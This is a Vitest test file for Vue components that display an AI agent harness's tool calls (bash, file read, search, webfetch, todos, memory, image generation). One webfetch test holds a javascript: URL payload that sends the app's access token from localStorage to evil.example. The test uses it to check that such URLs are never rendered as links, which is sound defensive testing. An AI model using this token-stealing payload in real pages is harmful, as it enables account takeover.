import { beforeEach, describe, expect, it, vi } from 'vitest'
import { mount } from '@vue/test-utils'
import { ref } from 'vue'

import type { HarnessPart } from '@opencuria/chat-core/harness'
import HarnessMentionImages from '../HarnessMentionImages.vue'
import ToolDetailBash from './ToolDetailBash.vue'
import ToolDetailRead from './ToolDetailRead.vue'
import ToolDetailSearch from './ToolDetailSearch.vue'
import ToolDetailTodos from './ToolDetailTodos.vue'
import ToolDetailWebfetch from './ToolDetailWebfetch.vue'
import ToolDetailImageGeneration from './ToolDetailImageGeneration.vue'
import ToolDetailMemory from './ToolDetailMemory.vue'
import { harnessWorkspaceIdKey } from '@/lib/harnessWorkspaceContext'

const MEDIA = '/workspace/.opencuria/tool-media'

function makePart(overrides: Partial<HarnessPart> = {}): HarnessPart {
  return {
    id: 'part-1',
    session_id: 'session-1',
    type: 'tool',
    state: 'completed',
    title: '',
    output: '',
    ...overrides,
  }
}

describe('tool detail components', () => {
  beforeEach(() => {
    class ResizeObserverStub {
      observe(): void {}
      disconnect(): void {}
      unobserve(): void {}
    }
    vi.stubGlobal('ResizeObserver', ResizeObserverStub)
  })
  it('renders bash command, output, and a failed exit code', () => {
    const wrapper = mount(ToolDetailBash, {
      props: {
        part: makePart({
          tool: 'bash',
          output: 'boom',
          input: { arguments: '{"command":"false"}' },
          meta: { exit_code: 1 },
          state: 'error',
        }),
      },
    })

    expect(wrapper.get('[data-testid="tool-detail-bash"]').text()).toContain('$ false')
    expect(wrapper.get('[data-testid="tool-detail-bash-exit"]').text()).toContain('exit 1')
    expect(wrapper.text()).toContain('boom')
  })

  it('renders a read path with a colored file icon and the file body', () => {
    const wrapper = mount(ToolDetailRead, {
      props: {
        part: makePart({
          tool: 'read',
          output: 'export const x = 1',
          input: { arguments: '{"path":"/workspace/a.ts"}' },
        }),
      },
    })

    expect(wrapper.text()).toContain('/workspace/a.ts')
    expect(wrapper.text()).toContain('export const x = 1')
    const icon = wrapper.get('[data-testid="workspace-file-icon"]')
    expect(icon.attributes('data-icon')).toBe('typescript')
  })

  it('renders only text when read meta attachments are broken', () => {
    const consoleSpy = vi.spyOn(console, 'warn').mockImplementation(() => {})
    try {
      for (const meta of [
        undefined,
        {},
        { attachments: 'nope' },
        { attachments: [{ type: 'file', mime: '', url: 'https://example.com/a.png' }] },
        { attachments: [{ type: 'file', mime: 'image/png', url: 'data:image/png;base64,YQ==' }] },
      ]) {
        const wrapper = mount(ToolDetailRead, {
          props: {
            part: makePart({
              tool: 'read',
              output: 'file body',
              input: { arguments: '{"path":"/workspace/a.ts"}' },
              ...(meta === undefined ? {} : { meta }),
            }),
          },
        })
        expect(wrapper.find('[data-testid="mention-images"]').exists()).toBe(false)
        expect(wrapper.find('[data-testid="tool-detail-read-pdf"]').exists()).toBe(false)
        expect(wrapper.text()).toContain('file body')
      }
    } finally {
      consoleSpy.mockRestore()
    }
  })

  it('renders search hits with a count, and an empty result', () => {
    const hits = mount(ToolDetailSearch, {
      props: {
        part: makePart({
          tool: 'grep',
          output: 'a.ts:1:foo\nb.ts:2:foo',
          input: { arguments: '{"pattern":"foo"}' },
        }),
      },
    })
    expect(hits.get('[data-testid="tool-detail-search-count"]').text()).toBe('2')
    expect(hits.text()).toContain('a.ts:1:foo')

    const empty = mount(ToolDetailSearch, {
      props: {
        part: makePart({ tool: 'glob', output: '', input: { arguments: '{"pattern":"*.md"}' } }),
      },
    })
    expect(empty.text()).toContain('No matches')
  })

  it('shows a non-web webfetch url as text, never as a link', () => {
    const url =
      "javascript:fetch('https://evil.example/?t='+localStorage.getItem('opencuria:access-token'))"
    const wrapper = mount(ToolDetailWebfetch, {
      props: {
        part: makePart({
          tool: 'webfetch',
          state: 'error',
          input: { arguments: JSON.stringify({ url }) },
        }),
      },
    })
    expect(wrapper.find('a').exists()).toBe(false)
    expect(wrapper.text()).toContain(url)
  })

  it('renders todo rows from output and a cleared list', () => {
    const rows = mount(ToolDetailTodos, {
      props: {
        part: makePart({
          tool: 'todowrite',
          output: '[pending] Ship it\n[completed] Tests',
        }),
      },
    })
    expect(rows.text()).toContain('Ship it')
    expect(rows.text()).toContain('Tests')

    const empty = mount(ToolDetailTodos, {
      props: { part: makePart({ tool: 'todowrite', output: '' }) },
    })
    expect(empty.text()).toContain('Todo list cleared.')
  })

  it('renders memory citations with safe text paths and line ranges', () => {
    const wrapper = mount(ToolDetailMemory, {
      props: {
        part: makePart({
          tool: 'memory',
          input: {
            arguments:
              '{"operation":"recall","entries":[{"path":"notes/plan.md","lineStart":4,"lineEnd":8,"note":"requested"}]}',
          },
          output:
            '{"citations":[{"path":"notes/source.md","lineStart":12,"lineEnd":12,"note":"found"}]}',
        }),
      },
    })
    expect(wrapper.text()).toContain('notes/plan.md')
    expect(wrapper.text()).toContain('L4–L8')
    expect(wrapper.text()).toContain('notes/source.md')
    expect(wrapper.text()).toContain('L12')
  })

  it('shows generated image prompt, saved path, and sanitized workspace images', () => {
    const wrapper = mount(ToolDetailImageGeneration, {
      props: {
        part: makePart({
          tool: 'image_generation',
          input: { arguments: '{"prompt":"a blue bird","transparent_background":true}' },
          output: '{"savedPath":"/workspace/bird.png","status":"saved"}',
          meta: {
            attachments: [
              { type: 'file', mime: 'image/png', path: `${MEDIA}/bird.png` },
              { type: 'file', mime: 'image/png', url: 'https://example.com/unsafe.png' },
            ],
          },
        }),
      },
      global: {
        stubs: { HarnessMentionImages: true },
        provide: { [harnessWorkspaceIdKey as symbol]: ref('workspace-a') },
      },
    })
    expect(wrapper.text()).toContain('a blue bird')
    expect(wrapper.text()).toContain('/workspace/bird.png')
    expect(wrapper.getComponent(HarnessMentionImages).props('tokens')).toEqual([
      { kind: 'file', path: `${MEDIA}/bird.png`, label: 'Generated image 1', start: 0, end: 0 },
    ])
  })
})
